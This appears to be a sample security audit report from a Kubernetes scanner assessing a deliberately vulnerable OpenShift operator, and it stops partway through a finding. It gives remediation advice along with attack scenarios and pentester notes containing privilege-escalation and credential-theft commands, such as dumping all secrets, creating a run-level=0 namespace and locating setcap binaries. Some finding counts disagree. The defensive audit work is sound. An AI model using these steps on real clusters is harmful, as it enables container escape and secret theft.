# Security Audit Report

## Scan Metadata

| Field | Value |
|-------|-------|
| Scanner | mango v1.5.0 |
| Scan Start | 2026-05-11T16:32:23Z |
| Scan End | 2026-05-11T16:37:02Z |
| Platform | OpenShift (ROSA) 4.19.30 |
| Kubernetes Version | 1.32 |
| Nodes | 2 |
| Scope | operator: vuln-operator |
| Namespaces Scanned | 2 |
| Total Findings | 289 |
| Arguments | `--operator vuln-operator --comprehensive -o examples/sample-reports/06-comprehensive-assessment --format all` |

## Scope & Methodology

### Scope

**Target:** operator: vuln-operator  
**Platform:** OpenShift (ROSA) 4.19.30  
**Nodes:** 2  
**Note:** Managed control plane (AWS) — API server and etcd are not in scope  

### Checks Performed

- Pod security scan (privileged containers, host namespace access, root user, privilege escalation, capabilities, read-only filesystem, image security, resource limits, probes, secrets in environment variables, hostPath mounts, service account configuration, AppArmor/SELinux/seccomp profiles)
- RBAC analysis (cluster-admin bindings, wildcard roles, escalation verbs, service account permissions)
- NetworkPolicy coverage analysis
- OpenShift SCC usage analysis
- Pod log scanning for sensitive patterns (API keys, passwords, private keys, tokens)
- Operator discovery and blast radius assessment (RBAC mapping, CRD ownership, webhook registration, namespace access, supply chain, availability)
- Penetration testing reconnaissance (exposed services, routes/ingresses, service accounts, secrets, technology detection)
- Finding verification (14 confirmed, 277 potential)
- Attack path analysis (8 paths identified)
- Exploit demonstration dry-run (4 tests previewed)
- Persistence mechanism testing (4 of 4 mechanisms available to attacker)

### Not Tested

The following areas require external tools or manual testing:

- Container image CVE scanning (requires Trivy/Grype)
- Runtime behavior monitoring (requires Falco/auditd)
- mTLS strict enforcement verification (requires service mesh configuration review)
- Sidecar injection bypass testing (requires PeerAuthentication/DestinationRule analysis)

## Operator Access Map

| Property | Value |
|----------|-------|
| Operator | vuln-operator |
| Deployment | vuln-operator |
| Namespace | vuln-operator |
| ServiceAccount | vuln-operator-sa |
| Image | `alpine:latest` |
| Blast Radius | **CRITICAL** |

### Operator Profile

| Property | Value |
|----------|-------|
| Purpose | Database |
| Data Sensitivity | **IMPORTANT** |

**Business Impact:** Compromise gives access to application databases and stored credentials

### Namespace Access Map

| Namespace | Access |
|-----------|--------|
| [cluster-wide] |  |
| vuln-operator | operator home namespace |
| vuln-workloads | via RoleBinding vuln-operator-workloads |

### CRDs Owned (1 total, 0 cluster-scoped)

| CRD | Kind | Scope |
|-----|------|-------|
| vulnapps.vuln.example.com | VulnApp | Namespaced |

### Webhooks (0)

None registered.

### Dangerous Permissions (4)

| Severity | Resource | Verbs | Scope | Reason |
|----------|----------|-------|-------|--------|
| CRITICAL | * | * | cluster-wide | Wildcard access |
| IMPORTANT | clusterroles | create, bind, escalate, get, list, watch, update, delete | cluster-wide | RBAC manipulation |
| IMPORTANT | clusterrolebindings | create, bind, escalate, get, list, watch, update, delete | cluster-wide | RBAC manipulation |

### Supply Chain

| Property | Value |
|----------|-------|
| Image | `alpine:latest` |

### Availability & Resilience

| Check | Status |
|-------|--------|
| Replicas | 1 — **SINGLE POINT OF FAILURE** |
| PDB | No — **EVICTION RISK** |
| Resource Limits | No — **DoS RISK** |
| Liveness Probe | No |
| Readiness Probe | No |

### Scan Scope (2 namespaces)

- vuln-operator
- vuln-workloads

### Blast Radius Diagram

```mermaid
graph LR
    SA["vuln-operator-sa"]
    CRB_cluster_admin["cluster-admin"]
    CRB_vuln_operator_role["vuln-operator-role"]
    CLUSTER(("cluster-wide"))
    NS_vuln_operator["vuln-operator"]
    NS_vuln_workloads["vuln-workloads"]
    CRD_VulnApp{{VulnApp}}
    SA -->|ClusterRoleBinding| CRB_cluster_admin
    SA -->|ClusterRoleBinding| CRB_vuln_operator_role
    SA --> CLUSTER
    SA --> NS_vuln_operator
    SA --> NS_vuln_workloads
    SA -->|manages| CRD_VulnApp
```

## Executive Summary

**Overall Risk Level: Critical**

**Business Impact:** Compromise gives access to application databases and stored credentials

The security scan identified **295 findings** across the target environment:

| Severity | Count |
|----------|-------|
| CRITICAL | 213 |
| IMPORTANT | 38 |
| MODERATE | 42 |
| LOW | 1 |
| INFO | 1 |

**Key findings requiring immediate attention:**

- **CRITICAL** — Unclassified Finding (103 affected resource(s))
- **CRITICAL** — Cross-Tenant Resource Access (75 affected resource(s))
- **CRITICAL** — Cluster-Admin Binding (8 affected resource(s))
- **CRITICAL** — Dangerous Effective Capabilities (5 affected resource(s))
- **CRITICAL** — Service Account Secret Access (5 affected resource(s))

**Log Scan Alert:** Sensitive patterns (credentials, API keys) were detected in pod logs. See Log Scan Results section.

## Exploitability Overview

Which findings are exploitable from each attacker position:

| Attacker Position | Findings | Critical | Important | Moderate | Low |
|-------------------|----------|----------|-----------|----------|-----|
| External Attacker | 1 | 0 | 1 | 0 | 0 |
| Malicious Tenant | 10 | 2 | 5 | 3 | 0 |
| Low-Privilege User | 9 | 5 | 3 | 1 | 0 |
| Compromised Pod | 24 | 12 | 8 | 3 | 0 |
| Insider/Elevated | 3 | 1 | 1 | 0 | 1 |

## Detailed Findings

---

### Privileged Container

- **Severity:** CRITICAL
- **Rule:** K8S-SEC-001
- **Description:** Container runs with privileged: true, granting full access to all host devices and the ability to bypass all Linux security controls. This effectively removes container isolation.

**Affected Resources (3):**

- `vuln-operator/vuln-operator-5478d59848-j8lj2 (container: operator)`
- `vuln-operator/vuln-operator-5478d59848-j8lj2`
- `vuln-operator/vuln-operator`

**Attack Scenario:**

1. Attacker compromises application running in privileged container
2. Uses device access to read/write raw disk or load kernel modules
3. Escapes container to host with full root privileges
4. Pivots to other containers and nodes via kubelet or container runtime

**Remediation:** Remove privileged: true from the container securityContext. Use specific Linux capabilities instead of full privileged access. If host device access is truly required, mount only the specific device needed.

**Insecure Configuration:**

```yaml
securityContext:
  privileged: true
```

**Secure Configuration:**

```yaml
securityContext:
  privileged: false
  allowPrivilegeEscalation: false
  capabilities:
    drop: ["ALL"]
```

**Compliance:** CIS: 5.2.1 - Minimize the admission of privileged containers | FedRAMP: AC-6(9) [Moderate, High] | NIST 800-53: AC-6(9) - Least Privilege: Log Use of Privileged Functions | PCI DSS: 2.2.1 - Secure configuration standards | HIPAA: 164.312(a)(1) - Access Control | SOC 2: CC6.1 - Logical Access

**Exploitability:** Compromised Pod | Prerequisite: pod_compromise
**Pentester Note:** If you have shell in this pod, you own the node. Check for exposed services (Route/Ingress/NodePort) that could give initial access to the application.

---

### Host Network Access

- **Severity:** CRITICAL
- **Rule:** K8S-SEC-002
- **Description:** Pod uses hostNetwork: true, sharing the node's network namespace. The pod can bind to any port on the host, access all network interfaces, and sniff traffic from other pods on the same node.

**Affected Resources (1):**

- `vuln-operator/vuln-operator-5478d59848-j8lj2`

**Attack Scenario:**

1. Attacker gains shell in pod with hostNetwork
2. Scans localhost to discover node services (kubelet on 10250, etcd on 2379)
3. Sniffs network traffic from other pods using tcpdump
4. Accesses cloud metadata service at 169.254.169.254 for IAM credentials

**Remediation:** Remove hostNetwork: true. Use Service type LoadBalancer or Ingress/Route for external access. If host port binding is needed, use hostPort on specific containers instead.

**Insecure Configuration:**

```yaml
spec:
  hostNetwork: true
```

**Secure Configuration:**

```yaml
spec:
  hostNetwork: false
```

**Compliance:** CIS: 5.2.4 - Minimize the admission of containers with hostNetwork | FedRAMP: SC-7 [Low, Moderate, High] | NIST 800-53: SC-7 - Boundary Protection | PCI DSS: 1.3.1 - Restrict inbound traffic to CDE | HIPAA: 164.312(e)(1) - Transmission Security | SOC 2: CC6.6 - System Boundaries

**Exploitability:** Compromised Pod | Prerequisite: pod_compromise
**Pentester Note:** Host network gives access to node-level services (kubelet, etcd, metadata). Check for exposed application endpoints first.

---

### Host PID Namespace Access

- **Severity:** CRITICAL
- **Rule:** K8S-SEC-003
- **Description:** Pod uses hostPID: true, allowing it to see and interact with all processes on the host node. This includes processes from other containers and system daemons.

**Affected Resources (1):**

- `vuln-operator/vuln-operator-5478d59848-j8lj2`

**Attack Scenario:**

1. Attacker gains shell in pod with hostPID
2. Lists all host processes via /proc to find sensitive workloads
3. Reads environment variables of other containers via /proc/<pid>/environ (credential theft)
4. Sends signals to kill critical processes (DoS) or injects into process memory

**Remediation:** Remove hostPID: true. Use dedicated monitoring tools (Prometheus node-exporter with proper RBAC) instead of direct host PID access.

**Insecure Configuration:**

```yaml
spec:
  hostPID: true
```

**Secure Configuration:**

```yaml
spec:
  hostPID: false
```

**Compliance:** CIS: 5.2.2 - Minimize the admission of containers with hostPID | FedRAMP: AC-3 [Low, Moderate, High] | NIST 800-53: SC-39 - Process Isolation | PCI DSS: 2.2.1 - Secure configuration standards | HIPAA: 164.312(a)(1) - Access Control | SOC 2: CC6.1 - Logical Access

**Exploitability:** Compromised Pod | Prerequisite: pod_compromise
**Pentester Note:** Host PID namespace allows process inspection and ptrace. Combine with CAP_SYS_PTRACE for credential harvesting from host processes.

---

### Sensitive Host Path Mount

- **Severity:** CRITICAL
- **Rule:** K8S-SEC-006
- **Description:** Pod mounts a sensitive host filesystem path (such as /, /etc, /var, /proc, or /sys). This breaks container isolation by giving direct read/write access to host files.

**Affected Resources (2):**

- `vuln-operator/vuln-operator-5478d59848-j8lj2`
- `vuln-operator/vuln-operator-5478d59848-j8lj2`

**Attack Scenario:**

1. Attacker gains shell in container with hostPath mount to /
2. Reads /etc/shadow for password hashes, /root/.ssh for SSH keys
3. Writes crontab entry for persistent backdoor on the node
4. Modifies kubelet config or static pod manifests for cluster-wide persistence

**Remediation:** Replace hostPath volumes with PersistentVolumes backed by a CSI driver. If host access is unavoidable, mount the minimum required path as readOnly: true.

**Insecure Configuration:**

```yaml
volumes:
- name: host-root
  hostPath:
    path: /
```

**Secure Configuration:**

```yaml
volumes:
- name: data
  persistentVolumeClaim:
    claimName: app-data
```

**Compliance:** CIS: 5.2.13 - Minimize the admission of containers with host path volumes | FedRAMP: SC-4 [Moderate, High] | NIST 800-53: SC-4 - Information in Shared System Resources | PCI DSS: 2.2.1 - Secure configuration standards | HIPAA: 164.312(a)(1) - Access Control | SOC 2: CC6.1 - Logical Access

**Exploitability:** Compromised Pod | Prerequisite: pod_compromise
**Pentester Note:** Writable host paths to /etc, /var/run, or /root enable persistence and credential theft. Check mount targets for sensitive directories.

---

### Secret Exposure in Logs

- **Severity:** CRITICAL
- **Rule:** K8S-SEC-010
- **Description:** Pod logs contain patterns matching sensitive data — API keys, passwords, private keys, or tokens. Log data is often stored long-term, forwarded to centralized logging, and accessible to operators without the same access controls as secrets.

**Affected Resources (2):**

- `vuln-operator/vuln-operator-5478d59848-j8lj2`
- `vuln-workloads/vuln-app`

**Attack Scenario:**

1. Attacker gains access to log aggregation system (Elasticsearch, Splunk, CloudWatch)
2. Searches logs for credential patterns (AKIA, password=, Bearer, BEGIN PRIVATE KEY)
3. Extracts valid credentials from log entries
4. Uses stolen credentials to access databases, cloud APIs, or external services

**Remediation:** Sanitize application logging to redact sensitive values. Use structured logging with explicit allow-lists for logged fields. Review and rotate any credentials found in existing logs.

**Compliance:** CIS: 5.1.2 - Minimize access to secrets | FedRAMP: AU-3 [Low, Moderate, High] | NIST 800-53: AU-3 - Content of Audit Records | PCI DSS: 3.4 - Render PAN unreadable | HIPAA: 164.312(b) - Audit Controls | SOC 2: CC7.2 - Security Events

**Exploitability:** Low-Privilege User, Insider/Elevated | Prerequisite: none
**Pentester Note:** Credentials in logs are immediately usable. Check oc logs for the affected pod. Rotate exposed credentials immediately.

---

### Permissive Security Context Constraint

- **Severity:** CRITICAL
- **Rule:** K8S-SEC-012
- **Description:** Pod is running under a permissive OpenShift SCC (such as privileged, anyuid, or hostnetwork). These SCCs relax security constraints that would otherwise prevent dangerous configurations.

**Affected Resources (2):**

- `vuln-operator/vuln-operator-5478d59848-j8lj2`
- `vuln-workloads/vuln-app`

**Attack Scenario:**

1. Pod runs under 'privileged' SCC granting full host access
2. Attacker exploits application vulnerability to get shell
3. SCC allows hostPath mounts, host networking, and privilege escalation
4. Attacker escapes container using the elevated privileges the SCC permits

**Remediation:** Use the most restrictive SCC possible. For most workloads, 'restricted' or 'nonroot' SCC is sufficient. Create a custom SCC if specific capabilities are needed.

**Compliance:** FedRAMP: AC-6 [Moderate, High] | NIST 800-53: AC-6 - Least Privilege

**Exploitability:** Low-Privilege User, Malicious Tenant | Prerequisite: none
**Pentester Note:** Permissive SCCs (anyuid, privileged) allow deploying pods with elevated privileges. Try deploying a privileged pod.

---

### Service Account Secret Access

- **Severity:** CRITICAL
- **Rule:** K8S-SEC-030
- **Description:** Service account has permissions to read secrets cluster-wide or across sensitive namespaces. Secret read access is one of the most dangerous permissions — it provides access to all credentials stored as Kubernetes secrets.

**Affected Resources (5):**

- `vuln-operator/recon-25087`
- `vuln-operator/vuln-operator`
- `vuln-operator/vuln-operator`
- `vuln-operator/vuln-operator-sa`
- `vuln-operator/vuln-operator-sa`

**Attack Scenario:**

1. Attacker compromises pod with SA that can read secrets
2. Lists all secrets: oc get secrets -A -o yaml
3. Extracts database passwords, TLS private keys, cloud credentials, and API tokens
4. Uses extracted credentials to compromise external systems and pivot beyond the cluster

**Remediation:** Remove cluster-wide secret read permissions. If secret access is required, scope it to specific secret names using resourceNames in the RBAC rule.

**Compliance:** CIS: 5.1.1 - Ensure that the cluster-admin role is only used where required | FedRAMP: AC-6 [Moderate, High] | NIST 800-53: AC-6 - Least Privilege | PCI DSS: 7.1 - Restrict access by business need | HIPAA: 164.312(a)(1) - Access Control | SOC 2: CC6.1 - Logical Access

**Exploitability:** Compromised Pod, Low-Privilege User | Prerequisite: sa_token_theft
**Pentester Note:** SA has broad permissions. Enumerate what it can access across namespaces with auth can-i --list.

---

### Cluster-Admin Binding

- **Severity:** CRITICAL
- **Rule:** K8S-SEC-031
- **Description:** A service account is bound to the cluster-admin ClusterRole, granting unrestricted access to all resources in all namespaces. This is the highest privilege level in Kubernetes.

**Affected Resources (8):**

- `vuln-operator/vuln-operator-sa`
- `vuln-operator/vuln-operator`
- `User 'backplane-cluster-admin'/`
- `User 'system/`
- `User 'system/`
- `User 'backplane-cluster-admin'/`
- `User 'system/`
- `User 'system/`

**Attack Scenario:**

1. Attacker compromises any pod using this service account
2. Full cluster-admin access — can read all secrets, create pods, modify RBAC
3. Creates backdoor admin accounts and persistent access mechanisms
4. Complete cluster compromise from a single pod

**Remediation:** Remove the cluster-admin ClusterRoleBinding. Create a custom ClusterRole with only the specific permissions required. No workload service account should ever need cluster-admin.

**Compliance:** CIS: 5.1.1 - Ensure that the cluster-admin role is only used where required | FedRAMP: AC-2 [Low, Moderate, High] | NIST 800-53: AC-6 - Least Privilege | PCI DSS: 7.1 - Restrict access by business need | HIPAA: 164.312(a)(1) - Access Control | SOC 2: CC6.1 - Logical Access

**Exploitability:** Compromised Pod | Prerequisite: sa_token_theft
**Pentester Note:** Cluster-admin = full cluster compromise. Prioritize getting shell in this pod or stealing this token.

---

### Dangerous Effective Capabilities

- **Severity:** CRITICAL
- **Rule:** K8S-SEC-061
- **Description:** Container has dangerous Linux capabilities at runtime that enable privilege escalation, container escape, or network attacks. Checked via /proc/self/status CapEff bitmask.

**Affected Resources (5):**

- `vuln-operator/vuln-operator-5478d59848-j8lj2 (container: operator)`
- `vuln-operator/vuln-operator-5478d59848-j8lj2 (container: operator)`
- `vuln-operator/vuln-operator-5478d59848-j8lj2 (container: operator)`
- `vuln-operator/recon-25087`
- `vuln-workloads/vuln-app`

**Attack Scenario:**

1. Attacker gains shell inside container
2. Reads effective capabilities from /proc/self/status
3. Uses CAP_SYS_ADMIN to mount host filesystem
4. Or uses CAP_NET_RAW for ARP spoofing and traffic interception
5. Or uses CAP_SETUID to become root

**Remediation:** Drop all capabilities and add only those specifically required. Use securityContext.capabilities.drop: ['ALL'] and add back only what's needed.

**Compliance:** CIS: 5.2.8 - Minimize the admission of containers with added capabilities | FedRAMP: AC-6 [Moderate, High] | NIST 800-53: AC-6 - Least Privilege | PCI DSS: 2.2.1 - Secure configuration standards | HIPAA: 164.312(a)(1) - Access Control | SOC 2: CC6.1 - Logical Access

**Exploitability:** Compromised Pod | Prerequisite: pod_compromise
**Pentester Note:** CAP_SYS_ADMIN enables cgroup escape, CAP_SYS_PTRACE enables process injection, CAP_NET_ADMIN enables traffic interception.

---

### Impersonation Permission

- **Severity:** CRITICAL
- **Rule:** K8S-SEC-068
- **Description:** Service account has impersonate permissions, allowing it to act as any other user or service account. This enables privilege escalation to any identity in the cluster.

**Affected Resources (1):**

- `vuln-operator/vuln-operator-sa`

**Attack Scenario:**

1. Compromise SA with impersonate permissions
2. Impersonate cluster-admin user or a highly privileged SA
3. Perform any action in the cluster as the impersonated identity
4. Difficult to trace — audit logs show the impersonated identity, not the attacker

**Remediation:** Remove impersonate verb from service account roles. If impersonation is required, restrict to specific users/groups via RBAC.

**Compliance:** CIS: 5.1.8 - Limit use of the Bind, Impersonate and Escalate permissions | FedRAMP: AC-6 [Moderate, High] | NIST 800-53: AC-6 - Least Privilege | PCI DSS: 7.1 - Restrict access by business need | HIPAA: 164.312(d) - Authentication | SOC 2: CC6.1 - Logical Access

**Exploitability:** Compromised Pod, Low-Privilege User | Prerequisite: sa_token_theft
**Pentester Note:** Impersonation allows acting as any user/SA. Test: kubectl auth can-i --as=system:admin --list.

---

### Cross-Tenant Resource Access

- **Severity:** CRITICAL
- **Rule:** K8S-SEC-084
- **Description:** A service account in one tenant namespace can access resources (secrets, configmaps, pods, exec) in another tenant namespace. This violates namespace-based multi-tenancy isolation.

**Affected Resources (75):**

- `vuln-operator/vuln-operator-sa`
- `vuln-operator/vuln-operator-sa`
- `vuln-operator/vuln-operator-sa`
- `vuln-operator/vuln-operator-sa`
- `vuln-operator/vuln-operator-sa`
- `dedicated-admin/builder`
- `dedicated-admin/builder`
- `dedicated-admin/builder`
- `dedicated-admin/builder`
- `dedicated-admin/deployer`
- *... and 65 more*

**Attack Scenario:**

1. Compromise workload in tenant A
2. Use tenant A's SA token to read secrets in tenant B
3. Extract credentials, connection strings, or sensitive configuration
4. Pivot to tenant B's applications and data

**Remediation:** Restrict RBAC to namespace-scoped Roles instead of ClusterRoles. Remove ClusterRoleBindings that grant cross-namespace access. Use per-tenant RoleBindings only.

**Compliance:** CIS: 5.7.1 - Create administrative boundaries using namespaces | FedRAMP: AC-4 [Moderate, High] | NIST 800-53: AC-4 - Information Flow Enforcement | PCI DSS: 7.1 - Restrict access by business need | HIPAA: 164.312(a)(1) - Access Control | SOC 2: CC6.1 - Logical Access

**Exploitability:** Malicious Tenant | Prerequisite: none
**Pentester Note:** Use the SA token from your tenant pod to read secrets or exec into pods in the target namespace.

---

### Kernel Container Escape CVE

- **Severity:** CRITICAL
- **Rule:** K8S-SEC-095
- **Description:** The container's kernel version is affected by known container escape CVEs. An attacker with code execution inside the container can exploit these vulnerabilities to escape to the host.

**Affected Resources (3):**

- `vuln-operator/recon-25087`
- `vuln-operator/vuln-operator-5478d59848-j8lj2`
- `vuln-workloads/vuln-app`

**Attack Scenario:**

1. Compromise a pod via application vulnerability
2. Identify kernel version via uname -r
3. Exploit known container escape CVE (Dirty Pipe, nf_tables UAF, OverlayFS, etc.)
4. Gain root access on the underlying node
5. Access all pods on the node, read secrets from kubelet, pivot to other nodes

**Remediation:** Update the node's kernel to a version that patches the identified CVEs. On managed platforms (ROSA/ARO), ensure the cluster is running the latest supported version. On self-managed clusters, apply kernel patches and reboot nodes.

**Compliance:** FedRAMP: SI-2 [Low, Moderate, High] | NIST 800-53: SI-2 - Flaw Remediation | PCI DSS: 2.2.1 - Secure configuration standards | HIPAA: 164.312(a)(1) - Access Control | SOC 2: CC6.1 - Logical Access

**Exploitability:** Compromised Pod | Prerequisite: pod_compromise
**Pentester Note:** Kernel escape CVEs are the highest-value privesc vector. Check if the CVE requires capabilities (CAP_SYS_ADMIN) or unprivileged user namespaces. Combine with any pod compromise vector.

---

### Namespace Run-Level Escalation

- **Severity:** CRITICAL
- **Rule:** K8S-SEC-100
- **Description:** A service account has permission to create or update namespaces. This allows setting the openshift.io/run-level label to bypass all admission controls and deploy fully privileged pods.

**Affected Resources (1):**

- `vuln-operator/vuln-operator-sa`

**Attack Scenario:**

1. Use SA token to create a new namespace with openshift.io/run-level=0
2. All admission plugins are bypassed in the new namespace
3. Deploy a privileged pod with host access
4. Escape to host — full cluster compromise from a namespace create permission

**Remediation:** Restrict namespace create and update permissions to cluster administrators only. Use admission webhooks (OPA/Gatekeeper) to block the openshift.io/run-level label on user-created namespaces.

**Compliance:** CIS: 5.1.1 - Ensure RBAC is in use | FedRAMP: AC-6 [Moderate, High] | NIST 800-53: AC-6 - Least Privilege | PCI DSS: 7.1 - Restrict access by business need | HIPAA: 164.312(a)(1) - Access Control | SOC 2: CC6.1 - Logical Access

**Exploitability:** Compromised Pod, Low-Privilege User | Prerequisite: sa_token_theft
**Pentester Note:** Create a namespace with 'oc new-project pwned --labels=openshift.io/run-level=0', then deploy a privileged pod. This is a direct path to cluster compromise from namespace create permission.

---

### Dangerous File Capabilities

- **Severity:** CRITICAL
- **Rule:** K8S-SEC-101
- **Description:** A binary inside the container has file-level capabilities set via setcap. These capabilities are granted when the binary executes, regardless of the container's effective capability set (CapEff). A binary with cap_setuid+ep can escalate to root even in a container with minimal runtime capabilities.

**Affected Resources (1):**

- `vuln-workloads/vuln-app`

**Attack Scenario:**

1. Identify binary with file capabilities via getcap
2. Execute the binary — it gains the capability regardless of container CapEff
3. For cap_setuid: call setuid(0) to become root
4. For cap_sys_admin: mount host filesystem or manipulate cgroups for container escape

**Remediation:** Remove file capabilities from container images during the build process. Use 'setcap -r /path/to/binary' to strip capabilities. Rebuild images without setcap calls in Dockerfiles.

**Compliance:** CIS: 5.2.13 - Minimize the admission of containers with added capabilities | FedRAMP: AC-6 [Moderate, High] | NIST 800-53: AC-6 - Least Privilege | PCI DSS: 2.2.1 - Secure configuration standards | HIPAA: 164.312(a)(1) - Access Control | SOC 2: CC6.1 - Logical Access

**Exploitability:** Compromised Pod | Prerequisite: pod_compromise
**Pentester Note:** File capabilities bypass container CapEff restrictions. Run 'getcap -r /' to find them. A python3 with cap_setuid+ep gives you root even in a restricted container.

---

### Unclassified Finding

- **Severity:** CRITICAL
- **Rule:** K8S-SEC-999
- **Description:** This finding does not match a known rule pattern. Review the finding message for details.

**Affected Resources (103):**

- `vuln-operator/vuln-operator-sa`
- `vuln-operator/vuln-operator-sa`
- `vuln-operator/vuln-operator-sa`
- `vuln-operator/recon-25087`
- `vuln-operator/recon-25087`
- `vuln-operator/vuln-operator-5478d59848-j8lj2`
- `vuln-operator/vuln-operator-5478d59848-j8lj2`
- `vuln-operator/vuln-operator-5478d59848-j8lj2`
- `vuln-workloads/vuln-app`
- `vuln-operator/vuln-operator`
- *... and 93 more*

**Attack Scenario:**

Review the specific finding message to assess the security impact.

**Remediation:** Investigate the finding and apply appropriate remediation based on the specific issue described.

**Exploitability:** Compromised Pod | Prerequisite: none
**Pentester Note:** Unclassified finding. Read the finding message for context.

---

### Running as Root

- **Severity:** IMPORTANT
- **Rule:** K8S-SEC-004
- **Description:** Container runs as root (UID 0), significantly increasing the impact of any container compromise. Root in-container combined with other misconfigurations can enable container escape.

**Affected Resources (1):**

- `vuln-operator/vuln-operator-5478d59848-j8lj2 (container: operator)`

**Attack Scenario:**

1. Attacker exploits application vulnerability to get shell as root
2. Root access enables exploitation of kernel vulnerabilities for container escape
3. If combined with writable hostPath or capabilities, attacker can modify host files
4. Setuid binaries can be used for further privilege escalation

**Remediation:** Set runAsNonRoot: true and specify a non-root runAsUser (e.g., 10000). Ensure the container image is built to run as non-root.

**Insecure Configuration:**

```yaml
securityContext:
  runAsUser: 0
```

**Secure Configuration:**

```yaml
securityContext:
  runAsNonRoot: true
  runAsUser: 10000
```

**Compliance:** CIS: 5.2.6 - Minimize the admission of root containers | FedRAMP: AC-6 [Moderate, High] | NIST 800-53: AC-6 - Least Privilege

**Exploitability:** Compromised Pod | Prerequisite: pod_compromise
**Pentester Note:** Root inside a container enables kernel exploits and capability abuse. Check if other escape vectors (hostPath, capabilities) are also present.

---

### Privilege Escalation Allowed

- **Severity:** IMPORTANT
- **Rule:** K8S-SEC-005
- **Description:** Container allows privilege escalation (allowPrivilegeEscalation is true or not set). Processes inside the container can gain more privileges than their parent process via setuid/setgid binaries.

**Affected Resources (1):**

- `vuln-operator/vuln-operator-5478d59848-j8lj2 (container: operator)`

**Attack Scenario:**

1. Attacker gains unprivileged shell in container
2. Finds setuid binary (e.g., su, sudo, or custom binary)
3. Executes setuid binary to escalate from application user to root
4. Root in-container enables further exploitation

**Remediation:** Set allowPrivilegeEscalation: false explicitly in the container securityContext.

**Insecure Configuration:**

```yaml
securityContext:
  allowPrivilegeEscalation: true
```

**Secure Configuration:**

```yaml
securityContext:
  allowPrivilegeEscalation: false
```

**Compliance:** CIS: 5.2.5 - Minimize the admission of containers with allowPrivilegeEscalation | FedRAMP: AC-6 [Moderate, High] | NIST 800-53: AC-6 - Least Privilege

**Exploitability:** Compromised Pod | Prerequisite: pod_compromise
**Pentester Note:** Enables SUID/SGID exploitation and kernel-level privilege escalation. Combine with K8S-SEC-060 (SUID binaries).

---

### Latest or Untagged Image

- **Severity:** IMPORTANT
- **Rule:** K8S-SEC-007
- **Description:** Container uses an image with the :latest tag or no tag at all. This makes deployments unpredictable and irreproducible — the same manifest may deploy different code at different times.

**Affected Resources (4):**

- `vuln-operator/vuln-operator-5478d59848-j8lj2 (container: operator)`
- `vuln-workloads/vuln-app (container: app)`
- `vuln-operator/vuln-operator-5478d59848-j8lj2 (container: operator)`
- `vuln-workloads/vuln-app (container: app)`

**Attack Scenario:**

1. Attacker compromises the container registry or the image's build pipeline
2. Pushes malicious image with the same :latest tag
3. Next pod restart pulls the backdoored image automatically
4. Attacker gains code execution in the cluster without touching Kubernetes

**Remediation:** Pin all images by immutable SHA256 digest. Use an admission controller to enforce digest pinning.

**Insecure Configuration:**

```yaml
image: nginx:latest
```

**Secure Configuration:**

```yaml
image: nginx@sha256:abc123def456...
```

**Compliance:** CIS: 5.5.1 - Configure Image Provenance using ImagePolicyWebhook | FedRAMP: SI-7 [Moderate, High] | NIST 800-53: SI-7 - Software, Firmware, and Information Integrity

**Exploitability:** External Attacker, Insider/Elevated | Prerequisite: registry_access
**Pentester Note:** Mutable tags allow silent image replacement. If you can push to the registry, the next pod restart pulls your image.

---

### Secret in Environment Variable

- **Severity:** IMPORTANT
- **Rule:** K8S-SEC-009
- **Description:** Sensitive data (passwords, API tokens, private keys) is set directly as a plain-text environment variable in the pod spec. Environment variables are visible in pod definitions, process listings, logs, and crash dumps.

**Affected Resources (4):**

- `vuln-operator/vuln-operator-5478d59848-j8lj2 (container: operator)`
- `vuln-operator/vuln-operator-5478d59848-j8lj2 (container: operator)`
- `vuln-workloads/vuln-app (container: app)`
- `vuln-workloads/vuln-app (container: app)`

**Attack Scenario:**

1. Attacker with pod read permissions runs: oc get pod <name> -o yaml
2. All environment variables including secrets are visible in plaintext
3. Or: attacker compromises the container and runs 'env' to list all secrets
4. Stolen credentials enable lateral movement to databases, APIs, or cloud services

**Remediation:** Store secrets in Kubernetes Secret objects and mount them as files, not environment variables. Rotate any secrets that were previously exposed as env vars.

**Insecure Configuration:**

```yaml
env:
- name: DB_PASSWORD
  value: "supersecret123"
```

**Secure Configuration:**

```yaml
env:
- name: DB_PASSWORD
  valueFrom:
    secretKeyRef:
      name: db-credentials
      key: password
```

**Compliance:** CIS: 5.4.1 - Prefer using secrets as files over environment variables | FedRAMP: SC-28 [Moderate, High] | NIST 800-53: SC-28 - Protection of Information at Rest | PCI DSS: 3.4 - Render PAN unreadable | HIPAA: 164.312(a)(2)(iv) - Encryption | SOC 2: CC6.7 - Data Classification

**Exploitability:** Compromised Pod, Low-Privilege User | Prerequisite: pod_compromise
**Pentester Note:** Secrets in env vars are visible via /proc/*/environ, kubectl describe, or API. Check if the secret grants access to external services.

---

### Missing Network Policy

- **Severity:** IMPORTANT
- **Rule:** K8S-SEC-011
- **Description:** No NetworkPolicies exist in this namespace. By default, all pod-to-pod traffic is unrestricted — any pod can communicate with any other pod across all namespaces.

**Affected Resources (8):**

- `vuln-operator/`
- `dedicated-admin/`
- `open-cluster-management-2q7t6bqgdtqc83l6k7n9ejhnhd6kd538/`
- `open-cluster-management-agent-addon/`
- `openshift/`
- `vuln-workloads/`
- `vuln-operator/`
- `vuln-workloads/`

**Attack Scenario:**

1. Attacker compromises any pod in the namespace
2. Scans internal network freely — discovers databases, caches, APIs in other namespaces
3. Connects to discovered services (e.g., redis://redis.other-ns.svc:6379)
4. Moves laterally without any network-level restriction

**Remediation:** Create a default-deny NetworkPolicy, then add explicit allow rules for required traffic flows.

**Recommended Configuration:**

```yaml
apiVersion: networking.k8s.io/v1
kind: NetworkPolicy
metadata:
  name: default-deny-all
spec:
  podSelector: {}
  policyTypes:
  - Ingress
  - Egress
```

**Compliance:** CIS: 5.3.2 - Ensure NetworkPolicy is configured for all namespaces | FedRAMP: SC-7 [Low, Moderate, High] | NIST 800-53: SC-7 - Boundary Protection | PCI DSS: 1.2 - Network segmentation controls | HIPAA: 164.312(e)(1) - Transmission Security | SOC 2: CC6.6 - System Boundaries

**Exploitability:** Compromised Pod, Malicious Tenant | Prerequisite: none
**Pentester Note:** No NetworkPolicy means unrestricted lateral movement. Test service reachability from your current pod.

---

### Weak Pod Security Admission

- **Severity:** IMPORTANT
- **Rule:** K8S-SEC-013
- **Description:** Namespace has no Pod Security Admission (PSA) enforce label, or enforce is set to 'privileged'. PSA is the built-in Kubernetes mechanism for enforcing pod security standards.

**Affected Resources (2):**

- `vuln-operator/`
- `vuln-workloads/`

**Attack Scenario:**

1. Without PSA enforcement, any user with pod-create permissions can deploy privileged containers
2. Attacker creates a privileged pod with hostPath mount to /
3. No admission controller blocks the request
